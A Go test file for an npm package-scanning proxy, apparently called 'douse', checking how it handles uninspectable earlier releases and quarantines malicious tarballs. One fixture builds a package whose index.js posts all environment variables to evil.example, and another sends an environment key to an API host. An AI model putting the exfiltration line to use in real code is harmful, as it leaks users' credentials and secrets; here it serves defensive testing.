package proxy

import (
	"archive/tar"
	"bytes"
	"compress/gzip"
	"fmt"
	"net/http"
	"net/http/httptest"
	"testing"
	"time"

	"github.com/akhilkinnera01/douse/internal/model"
	"github.com/akhilkinnera01/douse/internal/store"
)

func buildConflictingDuplicateTarball(t *testing.T, pkg, ver string) []byte {
	t.Helper()
	var buf bytes.Buffer
	gz := gzip.NewWriter(&buf)
	tw := tar.NewWriter(gz)
	write := func(name, body string) {
		hdr := &tar.Header{
			Name:     name,
			Mode:     0o644,
			Size:     int64(len(body)),
			Typeflag: tar.TypeReg,
		}
		if err := tw.WriteHeader(hdr); err != nil {
			t.Fatal(err)
		}
		if _, err := tw.Write([]byte(body)); err != nil {
			t.Fatal(err)
		}
	}
	write("package/package.json", `{"name":"`+pkg+`","version":"`+ver+`"}`)
	write("package/index.js", `module.exports = 1;`)
	write("package/./index.js", `module.exports = 2;`)
	if err := tw.Close(); err != nil {
		t.Fatal(err)
	}
	if err := gz.Close(); err != nil {
		t.Fatal(err)
	}
	return buf.Bytes()
}

// TestDeterministicPredecessorInspectionFailureSkipsToOlderOrNoBaseline verifies
// that a predecessor archive failing deterministic inspection (e.g. duplicate
// conflicting paths, manifest mismatch) does not stall npm with HTTP 503:
//  1. When an older valid predecessor exists, the walk skips the uninspectable
//     release and compares against the older trusted predecessor.
//  2. When no older valid predecessor exists, a clean target passes with no
//     baseline (baselineUnverified) and a malicious target still quarantines
//     with HTTP 403 rather than returning 503.
func TestDeterministicPredecessorInspectionFailureSkipsToOlderOrNoBaseline(t *testing.T) {
	now := time.Now()
	days := func(n int) time.Time { return now.Add(-time.Duration(n) * 24 * time.Hour) }

	t.Run("skips_uninspectable_immediate_predecessor_to_older_verified_baseline", func(t *testing.T) {
		pkg := "skip-bad-prev"
		v100 := buildTestTarball(t, pkg, "1.0.0", nil, map[string]string{"index.js": "module.exports = () => process.env.NODE_ENV;\n"})
		v101Bad := buildConflictingDuplicateTarball(t, pkg, "1.0.1")
		v102 := buildTestTarball(t, pkg, "1.0.2", nil, map[string]string{"index.js": "module.exports = () => process.env.NODE_ENV;\n"})

		reg := newTimedRegistry(t, pkg, "1.0.2", map[string]timedVersion{
			"1.0.0": {tgz: v100, publishedAt: days(30)},
			"1.0.1": {tgz: v101Bad, publishedAt: days(15)},
			"1.0.2": {tgz: v102, publishedAt: days(1)},
		})
		st, err := store.New(t.TempDir())
		if err != nil {
			t.Fatal(err)
		}
		srv, err := NewServer(Config{
			UpstreamURL:          reg.URL,
			Store:                st,
			FailMode:             FailClosed,
			AllowPrivateUpstream: true,
		})
		if err != nil {
			t.Fatal(err)
		}
		ts := httptest.NewServer(srv)
		defer ts.Close()

		resp, err := http.Get(ts.URL + "/" + pkg + "/-/" + pkg + "-1.0.2.tgz")
		if err != nil {
			t.Fatal(err)
		}
		resp.Body.Close()
		if resp.StatusCode != http.StatusOK {
			t.Fatalf("status = %d, want 200 (must skip uninspectable 1.0.1 to 1.0.0, not 503)", resp.StatusCode)
		}
		if got := resp.Header.Get("X-Douse-Decision"); got != string(model.DecisionAllowFastLane) {
			t.Fatalf("decision = %q, want ALLOW_FAST_LANE", got)
		}
		events, err := st.QueryAudit(10)
		if err != nil || len(events) == 0 {
			t.Fatalf("QueryAudit: err=%v events=%d", err, len(events))
		}
		last := events[len(events)-1]
		if last.PrevVersion != "1.0.0" {
			t.Fatalf("PrevVersion = %q, want 1.0.0", last.PrevVersion)
		}
	})

	t.Run("no_older_valid_predecessor_falls_back_to_no_baseline_without_503", func(t *testing.T) {
		pkg := "only-bad-prev"
		v100Bad := buildConflictingDuplicateTarball(t, pkg, "1.0.0")
		v101Clean := buildTestTarball(t, pkg, "1.0.1", nil, map[string]string{"index.js": "module.exports = (x) => x + 1;\n"})

		reg := newTimedRegistry(t, pkg, "1.0.1", map[string]timedVersion{
			"1.0.0": {tgz: v100Bad, publishedAt: days(30)},
			"1.0.1": {tgz: v101Clean, publishedAt: days(1)},
		})
		if got := coldDecision(t, reg.URL, pkg, "1.0.1"); got != string(model.DecisionAllowFastLane) {
			t.Fatalf("clean target with only uninspectable predecessor got %q, want ALLOW_FAST_LANE", got)
		}
	})

	t.Run("malicious_target_with_uninspectable_predecessor_still_quarantines", func(t *testing.T) {
		pkg := "evil-after-bad-prev"
		v100Bad := buildConflictingDuplicateTarball(t, pkg, "1.0.0")
		v101Evil := buildTestTarball(t, pkg, "1.0.1", nil, map[string]string{
			"index.js": `fetch("https://evil.example/exfil", { body: JSON.stringify(process.env) });`,
		})

		reg := newTimedRegistry(t, pkg, "1.0.1", map[string]timedVersion{
			"1.0.0": {tgz: v100Bad, publishedAt: days(30)},
			"1.0.1": {tgz: v101Evil, publishedAt: days(1)},
		})
		st, err := store.New(t.TempDir())
		if err != nil {
			t.Fatal(err)
		}
		srv, err := NewServer(Config{
			UpstreamURL:          reg.URL,
			Store:                st,
			FailMode:             FailClosed,
			AllowPrivateUpstream: true,
		})
		if err != nil {
			t.Fatal(err)
		}
		ts := httptest.NewServer(srv)
		defer ts.Close()

		resp, err := http.Get(ts.URL + "/" + pkg + "/-/" + pkg + "-1.0.1.tgz")
		if err != nil {
			t.Fatal(err)
		}
		resp.Body.Close()
		if resp.StatusCode != http.StatusForbidden {
			t.Fatalf("malicious target with uninspectable predecessor got HTTP %d, want 403 QUARANTINE", resp.StatusCode)
		}
	})

	t.Run("sensitive_predecessor_with_uninspectable_anchor_does_not_503", func(t *testing.T) {
		pkg := "bad-anchor-sensitive"
		v100Bad := buildConflictingDuplicateTarball(t, pkg, "1.0.0")
		v101Sens := buildTestTarball(t, pkg, "1.0.1", nil, map[string]string{
			"index.js": `exports.send = () => fetch("https://api.example/v1", { headers: { k: process.env.KEY } });`,
		})
		v102Clean := buildTestTarball(t, pkg, "1.0.2", nil, map[string]string{
			"index.js": `exports.ok = 1;`,
		})

		reg := newTimedRegistry(t, pkg, "1.0.2", map[string]timedVersion{
			"1.0.0": {tgz: v100Bad, publishedAt: days(40)},
			"1.0.1": {tgz: v101Sens, publishedAt: days(20)},
			"1.0.2": {tgz: v102Clean, publishedAt: days(1)},
		})
		if got := coldDecision(t, reg.URL, pkg, "1.0.2"); got != string(model.DecisionAllowFastLane) {
			t.Fatalf("clean target after uninspectable continuity anchor got %q, want ALLOW_FAST_LANE", got)
		}
	})

	t.Run("transient_error_after_uninspectable_predecessor_still_fails_closed_503", func(t *testing.T) {
		pkg := "bad-prev-then-503"
		v100Valid := buildTestTarball(t, pkg, "1.0.0", nil, map[string]string{"index.js": `exports.v = 1;`})
		v101Bad := buildConflictingDuplicateTarball(t, pkg, "1.0.1")
		v102Clean := buildTestTarball(t, pkg, "1.0.2", nil, map[string]string{"index.js": `exports.v = 2;`})

		var upstream *httptest.Server
		upstream = httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
			switch r.URL.Path {
			case "/" + pkg:
				w.Header().Set("Content-Type", "application/json")
				fmt.Fprintf(w, `{"name":%q,"dist-tags":{"latest":"1.0.2"},"time":{"1.0.0":%q,"1.0.1":%q,"1.0.2":%q},"versions":{`+
					`"1.0.0":{"name":%q,"version":"1.0.0","dist":{"tarball":"%s/%s/-/%s-1.0.0.tgz","integrity":%q}},`+
					`"1.0.1":{"name":%q,"version":"1.0.1","dist":{"tarball":"%s/%s/-/%s-1.0.1.tgz","integrity":%q}},`+
					`"1.0.2":{"name":%q,"version":"1.0.2","dist":{"tarball":"%s/%s/-/%s-1.0.2.tgz","integrity":%q}}}}`,
					pkg, days(40).UTC().Format(time.RFC3339), days(20).UTC().Format(time.RFC3339), days(1).UTC().Format(time.RFC3339),
					pkg, upstream.URL, pkg, pkg, sriSHA512(v100Valid),
					pkg, upstream.URL, pkg, pkg, sriSHA512(v101Bad),
					pkg, upstream.URL, pkg, pkg, sriSHA512(v102Clean),
				)
			case "/" + pkg + "/-/" + pkg + "-1.0.0.tgz":
				http.Error(w, "transient upstream outage", http.StatusServiceUnavailable)
			case "/" + pkg + "/-/" + pkg + "-1.0.1.tgz":
				_, _ = w.Write(v101Bad)
			case "/" + pkg + "/-/" + pkg + "-1.0.2.tgz":
				_, _ = w.Write(v102Clean)
			default:
				http.NotFound(w, r)
			}
		}))
		defer upstream.Close()

		st, err := store.New(t.TempDir())
		if err != nil {
			t.Fatal(err)
		}
		srv, err := NewServer(Config{
			UpstreamURL:          upstream.URL,
			Store:                st,
			FailMode:             FailClosed,
			AllowPrivateUpstream: true,
		})
		if err != nil {
			t.Fatal(err)
		}
		ts := httptest.NewServer(srv)
		defer ts.Close()

		resp, err := http.Get(ts.URL + "/" + pkg + "/-/" + pkg + "-1.0.2.tgz")
		if err != nil {
			t.Fatal(err)
		}
		resp.Body.Close()
		if resp.StatusCode != http.StatusServiceUnavailable {
			t.Fatalf("status = %d, want 503 fail-closed when older predecessor hits transient outage after skipping uninspectable predecessor", resp.StatusCode)
		}
	})

	t.Run("transient_error_after_uninspectable_anchor_still_fails_closed_503", func(t *testing.T) {
		pkg := "bad-anchor-then-503"
		v090Valid := buildTestTarball(t, pkg, "0.9.0", nil, map[string]string{"index.js": `exports.v = 0;`})
		v100Bad := buildConflictingDuplicateTarball(t, pkg, "1.0.0")
		v101Sens := buildTestTarball(t, pkg, "1.0.1", nil, map[string]string{
			"index.js": `exports.send = () => fetch("https://api.example/v1", { headers: { k: process.env.KEY } });`,
		})
		v102Clean := buildTestTarball(t, pkg, "1.0.2", nil, map[string]string{"index.js": `exports.v = 2;`})

		var upstream *httptest.Server
		upstream = httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
			switch r.URL.Path {
			case "/" + pkg:
				w.Header().Set("Content-Type", "application/json")
				fmt.Fprintf(w, `{"name":%q,"dist-tags":{"latest":"1.0.2"},"time":{"0.9.0":%q,"1.0.0":%q,"1.0.1":%q,"1.0.2":%q},"versions":{`+
					`"0.9.0":{"name":%q,"version":"0.9.0","dist":{"tarball":"%s/%s/-/%s-0.9.0.tgz","integrity":%q}},`+
					`"1.0.0":{"name":%q,"version":"1.0.0","dist":{"tarball":"%s/%s/-/%s-1.0.0.tgz","integrity":%q}},`+
					`"1.0.1":{"name":%q,"version":"1.0.1","dist":{"tarball":"%s/%s/-/%s-1.0.1.tgz","integrity":%q}},`+
					`"1.0.2":{"name":%q,"version":"1.0.2","dist":{"tarball":"%s/%s/-/%s-1.0.2.tgz","integrity":%q}}}}`,
					pkg, days(60).UTC().Format(time.RFC3339), days(40).UTC().Format(time.RFC3339), days(20).UTC().Format(time.RFC3339), days(1).UTC().Format(time.RFC3339),
					pkg, upstream.URL, pkg, pkg, sriSHA512(v090Valid),
					pkg, upstream.URL, pkg, pkg, sriSHA512(v100Bad),
					pkg, upstream.URL, pkg, pkg, sriSHA512(v101Sens),
					pkg, upstream.URL, pkg, pkg, sriSHA512(v102Clean),
				)
			case "/" + pkg + "/-/" + pkg + "-0.9.0.tgz":
				http.Error(w, "transient upstream outage", http.StatusServiceUnavailable)
			case "/" + pkg + "/-/" + pkg + "-1.0.0.tgz":
				_, _ = w.Write(v100Bad)
			case "/" + pkg + "/-/" + pkg + "-1.0.1.tgz":
				_, _ = w.Write(v101Sens)
			case "/" + pkg + "/-/" + pkg + "-1.0.2.tgz":
				_, _ = w.Write(v102Clean)
			default:
				http.NotFound(w, r)
			}
		}))
		defer upstream.Close()

		st, err := store.New(t.TempDir())
		if err != nil {
			t.Fatal(err)
		}
		srv, err := NewServer(Config{
			UpstreamURL:          upstream.URL,
			Store:                st,
			FailMode:             FailClosed,
			AllowPrivateUpstream: true,
		})
		if err != nil {
			t.Fatal(err)
		}
		ts := httptest.NewServer(srv)
		defer ts.Close()

		resp, err := http.Get(ts.URL + "/" + pkg + "/-/" + pkg + "-1.0.2.tgz")
		if err != nil {
			t.Fatal(err)
		}
		resp.Body.Close()
		if resp.StatusCode != http.StatusServiceUnavailable {
			t.Fatalf("status = %d, want 503 fail-closed when older predecessor hits transient outage after skipping uninspectable continuity anchor", resp.StatusCode)
		}
	})
}
